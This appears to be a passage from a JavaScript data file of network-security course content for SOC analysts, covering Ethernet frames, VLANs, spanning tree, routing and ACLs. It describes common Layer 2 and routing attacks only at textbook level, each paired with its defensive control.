      definition: "An Ethernet frame is the Layer 2 data unit that carries all network traffic on LANs. It contains a destination MAC, source MAC, EtherType (identifying the L3 protocol), payload, and FCS (Frame Check Sequence for error detection). Every packet capture starts with Ethernet frames — understanding their structure is prerequisite for packet analysis.",
      keyPoints: [
        "Destination MAC (6 bytes): Where the frame is going",
        "Source MAC (6 bytes): Where the frame came from",
        "EtherType (2 bytes): 0x0800 = IPv4, 0x0806 = ARP, 0x86DD = IPv6",
        "Payload (46-1500 bytes): The encapsulated L3 packet",
        "FCS (4 bytes): CRC error check (dropped if corrupt)",
        "802.1Q tag: 4-byte VLAN tag inserted after source MAC"
      ],
      realWorldExample: "Packet capture shows frame: DST=ff:ff:ff:ff:ff:ff SRC=aa:bb:cc:11:22:33 Type=0x0806. Decode: Broadcast destination (all hosts), source MAC from a specific NIC, EtherType 0x0806 = ARP. This is an ARP request — normal. But if you see thousands per second from one MAC → ARP flood/spoofing attack.",
      whyItMatters: "Packet analysis tools (Wireshark) display Ethernet frames. Knowing the frame structure helps you read captures and identify L2 anomalies like MAC spoofing or VLAN tag manipulation.",
      fiveW1H: {
        what: "The Layer 2 Protocol Data Unit (PDU) consisting of: Preamble (7 bytes sync), SFD (1 byte), Destination MAC (6 bytes), Source MAC (6 bytes), 802.1Q tag (optional 4 bytes for VLAN), EtherType (2 bytes identifying L3 protocol), Payload (46-1500 bytes), and FCS (4 bytes CRC). This structure wraps every IP packet on a LAN.",
        why: "Every packet capture starts at L2 — you see Ethernet frames before anything else. MAC addresses identify devices at the physical layer. EtherType tells you what protocol is inside. FCS errors indicate hardware problems. 802.1Q tags reveal VLAN membership. Without frame-level understanding, packet analysis is impossible.",
        who: "Switch ASICs process frames in hardware at line speed. Network engineers analyze frames during troubleshooting. SOC analysts read frame headers in Wireshark during forensic investigations. IDS/IPS sensors inspect frame contents for attack signatures.",
        when: "Frame analysis is needed during: packet capture investigations, ARP anomaly detection, VLAN tag verification, MAC spoofing detection, and network performance troubleshooting (FCS errors, runts, giants).",
        where: "Ethernet frames are visible in: Wireshark packet captures, SPAN/mirror port outputs, network TAP devices, IDS packet logs, and switch port statistics (frame counters, error counters).",
        how: "Step 1: Open capture in Wireshark. Step 2: Read Destination MAC (broadcast? unicast? multicast?). Step 3: Read Source MAC and OUI lookup for manufacturer. Step 4: Check EtherType (0x0800=IPv4, 0x0806=ARP, 0x8100=802.1Q). Step 5: If 802.1Q tagged, read VLAN ID. Step 6: Examine payload based on EtherType."
      },
      domainIntegration: {
        soc: "L2 analysis in packet captures identifies ARP spoofing, MAC flooding, and VLAN hopping attacks",
        grc: "Network segmentation audits verify that VLAN tags are correctly applied at the frame level",
        dataSecurity: "802.1Q tags enforce data boundary separation — tagged frames crossing VLAN boundaries indicate misconfiguration",
        iam: "MAC-based network access control (NAC) uses frame source MAC for device authentication"
      }
    },
    {
      topic: "MAC address format and OUI lookup",
      definition: "A MAC address is a 48-bit hardware identifier assigned to every network interface. The first 24 bits (OUI - Organizationally Unique Identifier) identify the manufacturer. SOC analysts use OUI lookups to identify unknown devices on the network: if a MAC's OUI is 'Raspberry Pi Foundation', that might explain the suspicious IoT device on the server VLAN.",
      keyPoints: [
        "Format: XX:XX:XX:YY:YY:YY (OUI:Device-specific)",
        "OUI database: IEEE maintains public manufacturer registry",
        "Broadcast MAC: FF:FF:FF:FF:FF:FF (reaches all hosts in VLAN)",
        "MAC spoofing: Trivially easy — software can override hardware MAC",
        "Randomized MACs: Modern phones randomize MACs on Wi-Fi (breaks tracking)"
      ],
      realWorldExample: "Switch port security violation: Unknown MAC 00:0C:29:XX:XX:XX on server VLAN port. OUI lookup: 00:0C:29 = VMware. Someone plugged in a laptop running virtual machines on the server network. This violates security policy — investigate who and why.",
      whyItMatters: "OUI lookup is a fast triage tool. When an unknown device appears on the network, the manufacturer identification helps classify the threat level before deeper investigation."
    },
    {
      topic: "Switch forwarding decisions",
      definition: "A switch maintains a CAM (Content Addressable Memory) table that maps MAC addresses to physical ports. When a frame arrives, the switch looks up the destination MAC: if found, it forwards to that specific port (unicast). If not found, it floods to all ports in the VLAN (unknown unicast flooding). This behavior has security implications — MAC table overflow attacks force flooding, enabling sniffing.",
      keyPoints: [
        "Learn: Source MAC recorded with ingress port number",
        "Forward: Known destination MAC → specific port only",
        "Flood: Unknown destination MAC → all ports in VLAN",
        "CAM table aging: Entries expire after ~300 seconds of inactivity",
        "CAM overflow attack: Fill table with fake MACs → switch floods everything",
        "Port security: Limits MACs per port to prevent overflow"
      ],
      realWorldExample: "IDS detects unusual traffic patterns — hosts receiving frames not destined for them. Switch CAM table shows 100,000+ entries (capacity is 32,000). Table is full, switch is flooding all traffic. Attacker on VLAN 10 is running macof tool. Port security would have prevented this by limiting MACs per port.",
      whyItMatters: "Understanding switch behavior explains why certain attacks work and what controls prevent them. CAM overflow, MAC spoofing, and VLAN hopping all exploit fundamental switch operations."
    },
    {
      topic: "CAM table operation",
      definition: "The CAM table (also called MAC address table) is the brain of a switch. It dynamically learns which MAC addresses are reachable through which ports. This table drives all forwarding decisions and has finite capacity — typically 8K to 128K entries depending on the switch model.",
      keyPoints: [
        "Dynamic entries: Learned from source MAC of incoming frames",
        "Static entries: Manually configured, don't age out (for critical servers)",
        "Aging timer: Default 300 seconds — inactive MACs are removed",
        "Show mac address-table: Command to inspect current entries",
        "Capacity varies by model: Catalyst 2960 = 8K, Catalyst 9300 = 32K"
      ],
      realWorldExample: "Troubleshooting intermittent connectivity: User can ping gateway sometimes but not always. Check switch CAM table — user's MAC is flapping between two ports. This means a loop or the MAC appears on two switch ports simultaneously (possible MITM or cabling issue).",
      whyItMatters: "CAM table inspection is a fundamental troubleshooting and security investigation tool. MAC flapping indicates loops or attacks. Unknown MACs indicate rogue devices."
    },
    {
      topic: "Collision and broadcast domains",
      definition: "A collision domain is where simultaneous transmissions collide (relevant for hubs, not modern switches). A broadcast domain is the scope of a broadcast frame — typically one VLAN. Each VLAN = one broadcast domain. Excessive broadcasts degrade performance. Large flat networks (one broadcast domain) amplify both performance and security risks.",
      keyPoints: [
        "Switch: Each port is its own collision domain (full-duplex, no collisions)",
        "Broadcast domain: All ports in the same VLAN receive broadcasts",
        "ARP requests are broadcasts — more hosts = more broadcast traffic",
        "Broadcast storm: Loop causes exponential broadcast amplification",
        "VLANs segment broadcast domains — security AND performance benefit"
      ],
      realWorldExample: "Network monitoring shows 30% of all traffic is broadcasts. Investigation: 2,000 hosts in a single flat VLAN. Every ARP request from any host reaches all 2,000. Solution: Segment into department VLANs of 200-300 hosts each. Broadcasts drop to 3%, and security improves because VLANs enforce segmentation.",
      whyItMatters: "Broadcast domains directly affect both network performance and security. Properly sized VLANs reduce attack surface and improve monitoring efficiency."
    }
  ],

  // Module 105: VLANs & Network Segmentation
  105: [
    {
      topic: "VLAN concepts and benefits",
      definition: "A VLAN (Virtual Local Area Network) logically segments a physical switch into multiple isolated broadcast domains. Devices in VLAN 10 cannot communicate with VLAN 20 without a router or L3 switch making an explicit forwarding decision. This is the foundational network security control — segmentation limits an attacker's reach after initial compromise.",
      keyPoints: [
        "VLAN = logical segmentation, independent of physical location",
        "Default VLAN 1: All ports start here — security risk if unchanged",
        "Data VLAN: Carries user traffic (PCs, printers)",
        "Voice VLAN: Isolated for VoIP phones (QoS + security)",
        "Management VLAN: Switch/router management access — must be isolated",
        "VLAN reduces broadcast domain size AND limits lateral movement"
      ],
      realWorldExample: "Ransomware compromises a workstation in VLAN 10 (Sales). Without segmentation, it scans and infects all 500 hosts on the flat network. With VLANs: Sales (VLAN 10) is isolated. Ransomware can only reach 50 Sales hosts. Engineering (VLAN 20), Finance (VLAN 30), and Servers (VLAN 100) are unreachable — firewall between VLANs blocks the scan.",
      whyItMatters: "VLANs are the #1 reason lateral movement is contained in well-designed networks. Without VLANs, one compromised host can reach every other host on the network.",
      fiveW1H: {
        what: "A logical segmentation technology that creates isolated broadcast domains on a physical switch. Each VLAN has its own MAC address table, broadcast scope, and IP subnet. Inter-VLAN communication requires L3 routing, enabling security policy enforcement at the routing boundary.",
        why: "VLANs limit blast radius — the single most important factor in incident containment. Without VLANs, ransomware spreads to every host. With VLANs, lateral movement is confined to one segment. This is why every compliance framework mandates network segmentation.",
        who: "Network engineers design VLAN architecture. Security architects define segmentation policies. SOC analysts use VLAN information to assess blast radius during incidents. Compliance auditors verify VLAN segmentation meets PCI-DSS and ISO 27001 requirements.",
        when: "VLAN context is critical during: incident containment (which VLANs are affected?), lateral movement detection (is traffic crossing VLAN boundaries?), access control review (are VLANs properly isolated?), and change management (will this change affect segmentation?).",
        where: "VLAN configuration exists on: switches (access/trunk port assignments), routers/L3 switches (inter-VLAN routing), firewalls (VLAN-aware rules), SIEM (VLAN context enrichment), and network documentation (VLAN-to-subnet mapping).",
        how: "Step 1: Identify the VLAN of the affected host from the IP subnet. Step 2: Check VLAN boundaries — what other hosts are in the same VLAN? Step 3: Verify inter-VLAN ACLs — can the attacker cross to other VLANs? Step 4: Assess blast radius based on segmentation. Step 5: Consider quarantine VLAN isolation as containment action."
      },
      frameworks: [
        { name: "NIST SP 800-41", reference: "Network segmentation with VLANs" },
        { name: "CIS Controls", reference: "Control 12 - Network Infrastructure Management" },
        { name: "PCI DSS", reference: "Requirement 1.2 - Network segmentation" }
      ],
      domainIntegration: {
        soc: "VLAN boundaries determine blast radius — the first thing to check during any lateral movement alert",
        grc: "PCI-DSS requires cardholder data environment to be segmented from the rest of the network via VLANs",
        dataSecurity: "VLANs enforce data isolation — sensitive data VLANs have restricted inter-VLAN access",
        iam: "VLAN assignment can be dynamic based on user identity (802.1X + RADIUS VLAN assignment)"
      },
      operationalContext: {
        shiftRelevance: "VLAN boundaries determine blast radius during active incidents",
        analystAction: "During lateral movement alerts, check if source and destination are in the same VLAN",
        escalationTrigger: "Traffic crossing VLAN boundaries on unexpected ports = possible VLAN hopping or compromised router"
      }
    },
    {
      topic: "Access ports vs trunk ports",
      definition: "An access port belongs to exactly one VLAN and connects end devices (PCs, servers). A trunk port carries traffic for multiple VLANs between switches, adding 802.1Q tags to identify which VLAN each frame belongs to. Misconfigured trunk ports are a serious security risk — a user port accidentally set to trunk mode can access all VLANs.",
      keyPoints: [
        "Access port: Single VLAN, no tagging, for end devices",
        "Trunk port: Multiple VLANs, 802.1Q tagged, between switches",
        "Native VLAN on trunk: Untagged traffic — security risk if VLAN 1",
        "DTP (Dynamic Trunking Protocol): Auto-negotiates trunk — disable it",
        "Trunk pruning: Only allow needed VLANs on each trunk"
      ],
      realWorldExample: "Security audit finds 200 switch ports with DTP enabled. Attacker plugs into any port, sends DTP negotiate frames, port becomes trunk, attacker receives traffic from ALL VLANs. Fix: Disable DTP on all access ports (switchport nonegotiate), explicitly set ports as access or trunk.",
      whyItMatters: "Trunk port misconfiguration is one of the most common network security gaps. A single misconfigured port can expose the entire VLAN infrastructure to an attacker."
    },
    {
      topic: "802.1Q tagging",
      definition: "802.1Q inserts a 4-byte tag into the Ethernet frame header containing the VLAN ID (1-4094). Switches use this tag to determine which VLAN a frame belongs to when traversing trunk links. Understanding tagging is essential for packet captures on trunk ports and for understanding VLAN hopping attacks.",
      keyPoints: [
        "Tag inserted between Source MAC and EtherType in frame",
        "VLAN ID: 12-bit field (1-4094 possible VLANs)",
        "Priority: 3-bit CoS (Class of Service) for QoS",
        "Tagged frame is 4 bytes larger than untagged",
        "Double tagging attack: Attacker adds extra 802.1Q tag to reach other VLANs"
      ],
      realWorldExample: "Packet capture on trunk port shows frame with two 802.1Q tags: outer tag = VLAN 1 (native), inner tag = VLAN 100 (servers). Switch strips outer tag (native VLAN processing), forwards frame with inner tag to VLAN 100. Attacker on VLAN 1 just reached the server VLAN without going through the firewall.",
      whyItMatters: "Double tagging exploits the native VLAN processing on trunk ports. This is why changing the native VLAN from default (1) and ensuring access ports never use the native VLAN are critical security configurations."
    },
    {
      topic: "VLAN design best practices",
      definition: "Effective VLAN design maps network segments to business functions with security boundaries between them. Best practices prevent common attacks and simplify SOC operations by making traffic flows predictable and monitorable.",
      keyPoints: [
        "Change native VLAN from default 1 to an unused VLAN",
        "Disable DTP on all ports — explicitly configure access or trunk",
        "Prune VLANs on trunks — only carry VLANs that need to cross",
        "Separate management traffic into dedicated management VLAN",
        "Place unused ports in a 'parking lot' VLAN with no routing",
        "Document VLAN-to-subnet mapping for SOC reference"
      ],
      realWorldExample: "Pre-audit VLAN design: All 1,000 ports on VLAN 1, DTP enabled everywhere, native VLAN = 1, no trunk pruning. Post-remediation: 8 VLANs by department, DTP disabled, native VLAN = 999 (unused), trunks pruned, management on VLAN 900, unused ports in VLAN 998 (no gateway).",
      whyItMatters: "Default VLAN configurations are insecure by design. Every CCNA-level network professional should know how to harden VLANs — it's the most impactful security improvement for minimal effort."
    }
  ],

  // Module 106: Inter-VLAN Routing
  106: [
    {
      topic: "Router-on-a-stick configuration",
      definition: "Router-on-a-stick uses a single physical router interface with multiple subinterfaces — one per VLAN — connected to a switch trunk port. Each subinterface handles a different VLAN's traffic with its own IP address and 802.1Q encapsulation. While not ideal for performance, it's common in smaller networks and understanding it clarifies how inter-VLAN traffic flows.",
      keyPoints: [
        "Single physical link carries all VLAN traffic (potential bottleneck)",
        "Subinterfaces: Router interface divided logically per VLAN",
        "Each subinterface: IP address + 802.1Q VLAN tag",
        "Switch side: Trunk port carrying all relevant VLANs",
        "ACLs can be applied per subinterface for inter-VLAN filtering"
      ],
      realWorldExample: "Router Gi0/0.10 = 10.10.10.1/24 (VLAN 10, Finance). Gi0/0.20 = 10.10.20.1/24 (VLAN 20, Engineering). Finance user pings Engineering server: Traffic goes up the trunk to router, router routes between subinterfaces, traffic comes back down the trunk to VLAN 20. ACL on Gi0/0.10 can restrict Finance from accessing Engineering.",
      whyItMatters: "Understanding router-on-a-stick explains the fundamental concept of how VLANs communicate. All inter-VLAN routing — whether on a router or L3 switch — follows this same logical process."
    },
    {
      topic: "Layer 3 switch routing",
      definition: "A Layer 3 switch performs routing in hardware (ASICs) instead of software, providing wire-speed inter-VLAN routing. SVIs (Switch Virtual Interfaces) replace router subinterfaces. This is the standard enterprise approach — faster, more scalable, and simpler than router-on-a-stick.",
      keyPoints: [
        "SVI: Virtual interface representing a VLAN on the switch (e.g., interface VLAN 10)",
        "Hardware routing: ASICs route at line speed, no CPU bottleneck",
        "ip routing: Must be enabled on L3 switch (disabled by default)",
        "Each SVI gets an IP = default gateway for that VLAN's hosts",
        "ACLs on SVIs control inter-VLAN traffic flow"
      ],
      realWorldExample: "L3 switch configuration: interface Vlan10 / ip address 10.10.10.1 255.255.255.0. interface Vlan20 / ip address 10.10.20.1 255.255.255.0. With 'ip routing' enabled, VLAN 10 hosts (gateway 10.10.10.1) can reach VLAN 20 hosts. ACL applied to VLAN 10 SVI: deny Finance from accessing Engineering SSH (port 22).",
      whyItMatters: "L3 switches are the backbone of enterprise inter-VLAN routing. SOC analysts see SVI-level ACL logs daily — understanding how traffic flows through SVIs is essential for interpreting these logs."
    },
    {
      topic: "Inter-VLAN ACLs",
      definition: "Access Control Lists applied at inter-VLAN routing points control which VLANs can communicate and on which ports/protocols. This is where network segmentation becomes enforceable — VLANs alone separate broadcast domains, but ACLs enforce security policy at the routing boundary.",
      keyPoints: [
        "Applied to SVI or router subinterface (inbound or outbound)",
        "Standard ACL: Filters on source IP only",
        "Extended ACL: Filters on source/dest IP, ports, protocol",
        "Implicit deny at end of every ACL (anything not explicitly permitted is dropped)",
        "ACL logs show denied traffic — valuable for SOC monitoring"
      ],
      realWorldExample: "ACL on VLAN 10 SVI (Finance): PERMIT TCP 10.10.10.0/24 → 10.10.100.0/24 port 443 (HTTPS to servers). PERMIT TCP 10.10.10.0/24 → 10.10.100.10 port 1433 (SQL to DB). DENY IP 10.10.10.0/24 → 10.10.20.0/24 (block Finance → Engineering). Implicit DENY all. Now Finance can only reach approved servers on approved ports.",
      whyItMatters: "Inter-VLAN ACLs are the enforcement mechanism for zero-trust network segmentation. Every denied packet generates a log — SOC uses these deny logs to detect reconnaissance, lateral movement, and policy violations."
    }
  ],

  // Module 107: Spanning Tree Protocol
  107: [
    {
      topic: "Broadcast storms and their impact",
      definition: "A broadcast storm occurs when a network loop causes broadcast frames to circulate endlessly, amplifying with each pass. Within seconds, CPU utilization on all switches hits 100%, all legitimate traffic is drowned out, and the network becomes completely unusable. STP exists specifically to prevent this catastrophic failure.",
      keyPoints: [
        "Cause: Physical loop (two cables between same switches without STP)",
        "Effect: Exponential broadcast multiplication → network saturation",
        "Symptoms: 100% switch CPU, all ports saturated, packet loss",
        "Recovery: Physically disconnect the loop or enable STP",
        "Time to impact: Seconds — a single loop can take down an entire campus"
      ],
      realWorldExample: "Monday morning: Entire building loses network. All switches show 100% CPU. Investigation: Cleaning crew over the weekend accidentally connected a spare cable between two wall jacks, creating a loop between two access switches. STP was disabled on these ports for a 'performance optimization' that was actually a catastrophic misconfiguration.",
      whyItMatters: "Broadcast storms mimic DDoS attacks from the SOC perspective — network goes down, monitoring goes blind. Understanding STP helps SOC analysts quickly determine if an outage is a loop (accidental) or an attack.",
      fiveW1H: {
        what: "An uncontrolled feedback loop where broadcast frames circulate endlessly between switches connected by redundant links without STP. Each switch receives a broadcast, floods it out all ports, the other switch does the same — exponential amplification. A single loop can generate millions of frames per second.",
        why: "A broadcast storm takes down the entire network within seconds — switches hit 100% CPU, all legitimate traffic is drowned, and monitoring goes blind. The SOC cannot distinguish this from a DDoS attack without understanding STP. Knowing the difference is critical for correct incident classification.",
        who: "Network engineers configure STP and redundant links. NOC teams monitor for topology changes. SOC analysts must differentiate storms from attacks. Help desk receives the flood of 'network is down' tickets.",
        when: "Storms occur when: new cables create unintended loops, STP is misconfigured/disabled, or an attacker deliberately creates loops. Most common after physical moves, adds, or changes (MAC operations).",
        where: "Storm symptoms appear on: switch CPU monitors (100%), interface counters (broadcast floods), SIEM (if it can still receive data), NMS dashboards (mass device unreachable alerts).",
        how: "Step 1: Check if all switches show 100% CPU simultaneously (storm indicator). Step 2: Check STP status — is there a topology change? Step 3: Look for recently added/changed cables. Step 4: Identify the loop by checking interface broadcast counters. Step 5: Disconnect the loop or enable STP on affected ports."
      },
      domainIntegration: {
        soc: "Broadcast storms cause total loss of visibility — the SOC goes blind until the loop is resolved",
        grc: "Business continuity plans must account for broadcast storm scenarios and recovery procedures",
        dataSecurity: "During a storm, security monitoring is completely disrupted — potential cover for concurrent attacks",
        iam: "Authentication services (RADIUS, AD) become unreachable during storms — no new logins possible"
      },
      frameworks: [
        { name: "IEEE 802.1D", reference: "Spanning Tree Protocol" },
        { name: "IEEE 802.1w", reference: "Rapid Spanning Tree Protocol" }
      ]
    },
    {
      topic: "STP operation and port states",
      definition: "STP elects a root bridge, calculates the shortest path from every switch to the root, and blocks redundant links to eliminate loops while maintaining a loop-free topology. Each port transitions through states: Blocking → Listening → Learning → Forwarding. Only forwarding ports pass traffic.",
      keyPoints: [
        "Blocking: Port receives BPDUs but doesn't forward data (loop prevention)",
        "Listening: Processing BPDUs, participating in election (15 sec)",
        "Learning: Building MAC table but not forwarding yet (15 sec)",
        "Forwarding: Fully operational, passes data traffic",
        "Convergence time: Classic STP = 30-50 seconds (too slow for modern networks)"
      ],
      realWorldExample: "New switch added to network. Port connecting to existing switch enters blocking state for 30 seconds, then transitions through listening (15s) and learning (15s) before reaching forwarding. Total: ~50 seconds of no connectivity. During this time, users on that switch have no network. RSTP reduces this to under 1 second.",
      whyItMatters: "STP convergence delays affect network availability. SOC analysts must understand that brief outages during topology changes are normal STP behavior, not necessarily attacks."
    },
    {
      topic: "STP attack vectors",
      definition: "Attackers can manipulate STP by injecting crafted BPDUs (Bridge Protocol Data Units). By claiming to be the root bridge with a lower bridge priority, an attacker forces all traffic through their switch — enabling man-in-the-middle interception of the entire VLAN's traffic.",
      keyPoints: [
        "Root bridge attack: Send BPDUs with priority 0 → become root → all traffic flows through you",
        "BPDU flood: Overwhelm switches with BPDUs → cause instability/reconvergence",
        "BPDU Guard: Shuts down port if BPDU received (should be on all access ports)",
        "Root Guard: Prevents port from becoming root port (protects root placement)",
        "Loop Guard: Prevents blocked port from transitioning to forwarding if BPDUs stop"
      ],
      realWorldExample: "Attacker plugs rogue switch into access port, sends BPDUs with priority 0. Without BPDU Guard, the production switch accepts the rogue as the new root bridge. All VLAN traffic now routes through the attacker's switch → complete MITM. With BPDU Guard: Port immediately shuts down, syslog alert generated, SOC notified.",
      whyItMatters: "STP attacks are stealthy — traffic still flows, just through the attacker. BPDU Guard is a simple, essential control that every access port should have enabled."
    }
  ],

  // Module 108: Static & Dynamic Routing
  108: [
    {
      topic: "Routing table components",
      definition: "A routing table is the router's decision-making database: for every destination network, it lists the next hop, outgoing interface, and how the route was learned (static, connected, OSPF, etc.). SOC analysts encounter routing table references in firewall logs, traceroute outputs, and incident reports. Understanding routing tables helps trace attack paths across network boundaries.",
      keyPoints: [
        "Connected routes (C): Directly attached networks — added automatically",
        "Static routes (S): Manually configured by administrator",
        "OSPF routes (O): Learned dynamically from OSPF neighbors",
        "Default route (S*): Gateway of last resort — catches all unmatched traffic",
        "Administrative distance: Trustworthiness ranking (Connected=0, Static=1, OSPF=110)",
        "Longest prefix match: /32 wins over /24 which wins over /0"
      ],
      visualExample: {
        type: 'ascii-soc',
        title: 'Routing Table Analysis',
        items: [
          "┌──────────────────────────────────────────────────┐",
          "│  show ip route                                    │",
          "├──────────────────────────────────────────────────┤",
          "│  C  10.10.10.0/24  directly connected, Gi0/1    │",
          "│  C  10.10.20.0/24  directly connected, Gi0/2    │",
          "│  S  10.10.100.0/24 via 10.10.10.254             │",
          "│  O  10.20.0.0/16   via 10.10.10.1 [110/20]     │",
          "│  S* 0.0.0.0/0      via 203.0.113.1              │",
          "├──────────────────────────────────────────────────┤",
          "│  C = Connected | S = Static | O = OSPF          │",
          "│  S* = Default route (gateway of last resort)     │",
          "└──────────────────────────────────────────────────┘"
        ]
      },
      realWorldExample: "Traceroute to external server shows unexpected hop through 10.99.99.1 — an IP not in any documented subnet. Check routing table: A static route pointing to 10.99.99.1 was added last night at 2 AM. No change request exists. This is either unauthorized access or a compromised router. Investigate immediately.",
      whyItMatters: "Routing determines the path of ALL network traffic. A single malicious route can redirect traffic for interception. SOC analysts must be able to read routing tables to verify traffic paths during investigations.",
      frameworks: [
        { name: "MITRE ATT&CK", reference: "T1557 - Adversary-in-the-Middle" },
        { name: "CIS Controls", reference: "Control 12.2 - Establish and maintain network architecture" }
      ],
      operationalContext: {
        shiftRelevance: "Routing anomalies can indicate BGP hijacking or internal route manipulation",
        analystAction: "Compare current routing table against documented baseline during investigations",
        escalationTrigger: "Unexpected routes appearing without change requests = potential compromise"
      }
    },
    {
      topic: "Introduction to OSPF",
      definition: "OSPF (Open Shortest Path First) is the most common interior routing protocol in enterprise networks. It dynamically learns network topology, calculates shortest paths, and adapts to link failures. SOC analysts see OSPF-related events in router logs — neighbor state changes can indicate network issues or attacks.",
      keyPoints: [
        "Link-state protocol: Every router knows the full network topology",
        "Hello packets: Sent every 10 seconds to maintain neighbor relationships",
        "Neighbor states: Down → Init → Two-Way → Full (adjacency formed)",
        "SPF algorithm: Calculates shortest path tree for forwarding decisions",
        "OSPF areas: Hierarchical design — Area 0 is the backbone",
        "Authentication: MD5 or SHA to prevent rogue router injection"
      ],
      realWorldExample: "Router syslog: 'OSPF-5-ADJCHG: Neighbor 10.1.1.2 on GigabitEthernet0/1 changed state from FULL to DOWN'. This means a neighboring router lost connectivity. Could be: link failure (common), hardware issue, or an attacker disrupting the routing infrastructure. Check for correlated events.",
      whyItMatters: "OSPF neighbor flaps in logs can indicate network instability or attacks on routing infrastructure. Understanding OSPF states helps SOC analysts distinguish routine network events from security incidents."
    },
    {
      topic: "Routing protocol security",
      definition: "Without authentication, routing protocols trust any device that sends protocol messages. An attacker can inject false routes, causing traffic redirection (MITM), black holes (DoS), or suboptimal routing. Route authentication (MD5/SHA) ensures only authorized routers participate in routing decisions.",
      keyPoints: [
        "Unauthenticated OSPF: Any device can inject routes into the routing table",
        "Route injection attack: Advertise a more-specific route to hijack traffic",
        "Black hole routing: Advertise route to non-existent next hop → traffic dropped",
        "MD5 authentication: Shared key verifies OSPF message integrity",
        "Passive interfaces: Prevent OSPF on user-facing ports (no hellos sent)"
      ],
      realWorldExample: "Attacker connects rogue router to network port with OSPF enabled. Rogue router advertises 0.0.0.0/0 with lower metric than legitimate default route. All internet-bound traffic now routes through attacker. MD5 authentication on all OSPF interfaces would have rejected the rogue router's hellos.",
      whyItMatters: "Routing protocol attacks are devastating because they redirect ALL traffic silently. Authentication is the only protection, yet many enterprise networks still run unauthenticated routing protocols."
    }
  ],

  // Module 109: Network Security Fundamentals
  109: [
    {
      topic: "Standard and extended ACLs",
      definition: "ACLs are ordered lists of rules that routers and switches evaluate to permit or deny traffic. Standard ACLs filter on source IP only. Extended ACLs filter on source/destination IP, protocol, and port numbers. Every denied packet can be logged — these ACL deny logs are a primary data source for SOC monitoring.",
      keyPoints: [
        "Standard ACL: Source IP only — applied close to destination",
        "Extended ACL: Source IP, dest IP, protocol, ports — applied close to source",
        "Order matters: First match wins, implicit deny at end",
        "Named ACLs: Easier to manage than numbered (industry standard)",
        "Log keyword: Generates syslog for matched traffic → SOC visibility",
        "Deny any any log: Catch-all at end to log all denied traffic"
      ],
      realWorldExample: "Extended ACL: permit tcp 10.10.10.0/24 host 10.10.100.5 eq 443 log. deny ip 10.10.10.0/24 10.10.100.0/24 log. This allows VLAN 10 to reach only the web server on HTTPS, denies everything else to the server subnet, and logs both. SOC sees: Finance user tried SSH to database server → DENY log → investigate.",
      whyItMatters: "ACL deny logs are among the highest-value data sources in a SOC. They show what was attempted but blocked — reconnaissance scans, lateral movement attempts, and policy violations all appear here.",
      fiveW1H: {
        what: "Ordered rule lists evaluated sequentially by routers and switches for each packet. Standard ACLs filter on source IP only. Extended ACLs filter on source/destination IP, protocol, and ports. Each ACL ends with an implicit 'deny all'. The 'log' keyword generates syslog entries for matched packets.",
        why: "ACLs are the enforcement mechanism for network segmentation policy. Without ACLs, VLANs can communicate freely via routing. ACL deny logs are a primary SOC data source — they show every connection attempt that was blocked, revealing reconnaissance, lateral movement, and policy violations.",
        who: "Network engineers write and maintain ACLs. Security architects define the segmentation policy ACLs implement. SOC analysts consume ACL deny logs as a primary alert/investigation data source. Compliance auditors verify ACL rules match documented policies.",
        when: "ACLs are evaluated on every packet traversing the interface. ACL logs are reviewed continuously by SIEM correlation rules. Manual ACL review happens during: change management, incident investigation, compliance audits, and penetration test remediation.",
        where: "ACLs are applied on: router interfaces, L3 switch SVIs, firewall policies, cloud security groups (AWS/Azure equivalent), and VPN concentrator policies. ACL logs flow to: syslog servers, SIEM platforms, and compliance dashboards.",
        how: "Step 1: Read ACL deny log entry (source IP, dest IP, protocol, port). Step 2: Classify the denied traffic (legitimate user error? reconnaissance? lateral movement?). Step 3: Check frequency — 1 deny = noise, 1000 denies from same source = scan. Step 4: Cross-reference source with asset inventory. Step 5: If systematic scanning detected → escalate as potential reconnaissance."
      },
      domainIntegration: {
        soc: "ACL deny logs are a primary SIEM data source — every blocked connection attempt is visible for correlation",
        grc: "ACL rulesets are audited for PCI-DSS, HIPAA, and ISO 27001 compliance to verify segmentation",
        dataSecurity: "ACLs enforce data boundary controls — prevent unauthorized access to sensitive data segments",
        iam: "ACLs work with identity-based policies — restrict management access to authorized admin subnets only"
      },
      frameworks: [
        { name: "CIS Controls", reference: "Control 4.4 - Implement and manage a firewall on servers" },
        { name: "NIST SP 800-41", reference: "Guidelines on Firewalls and Firewall Policy" }
      ],
      operationalContext: {
        shiftRelevance: "ACL deny logs are reviewed every shift for anomalies and policy violations",
        analystAction: "Correlate ACL denies with source host behavior — one deny = noise, 1000 denies from same source = scan",
        escalationTrigger: "ACL denies from server subnet to external IPs = potential compromised server"
      }
    },
    {
      topic: "Port security configuration",
      definition: "Port security limits the number of MAC addresses allowed on a switch port and specifies what happens when a violation occurs (shutdown, restrict, or protect). This prevents unauthorized devices from connecting and stops CAM table overflow attacks.",
      keyPoints: [
        "Maximum MACs: Typically 1-2 per access port",
        "Sticky MAC: Switch learns and saves the first MAC seen",
        "Violation modes: Shutdown (disable port), Restrict (drop + log), Protect (drop silently)",
        "Shutdown mode: Port goes err-disabled, requires admin intervention",
        "Recovery: errdisable recovery cause psecure-violation (auto-recovery timer)"
      ],
      realWorldExample: "Port security violation: Port Gi1/0/15 shut down after detecting 3rd MAC address. Investigation: User connected a small unmanaged switch (hub) under their desk to share one port between their laptop and personal device. Port security caught the unauthorized device. This is a policy violation, not an attack — but the control worked.",
      whyItMatters: "Port security is the simplest, most effective control against rogue device connections. Without it, anyone can plug any device into any port."
    },
    {
      topic: "DHCP snooping and DAI",
      definition: "DHCP snooping validates DHCP messages and builds a binding table (IP-MAC-Port mapping). Dynamic ARP Inspection (DAI) uses this binding table to validate ARP packets — if an ARP reply doesn't match the DHCP snooping table, it's dropped. Together, they prevent rogue DHCP servers and ARP spoofing attacks.",
      keyPoints: [
        "DHCP snooping: Trusted ports (to DHCP server) and untrusted ports (user ports)",
        "Untrusted port sending DHCP OFFER = rogue DHCP → dropped and logged",
        "Binding table: Maps IP → MAC → VLAN → Port (from legitimate DHCP transactions)",
        "DAI: Validates ARP against binding table — spoofed ARP = dropped",
        "Both generate syslog events for SOC monitoring"
      ],
      realWorldExample: "DHCP snooping log: 'Rogue DHCP server detected on port Gi1/0/22, VLAN 10'. Someone plugged in a home router configured as a DHCP server. It was handing out 192.168.1.x addresses to corporate clients, breaking their connectivity. DHCP snooping blocked it and alerted the SOC.",
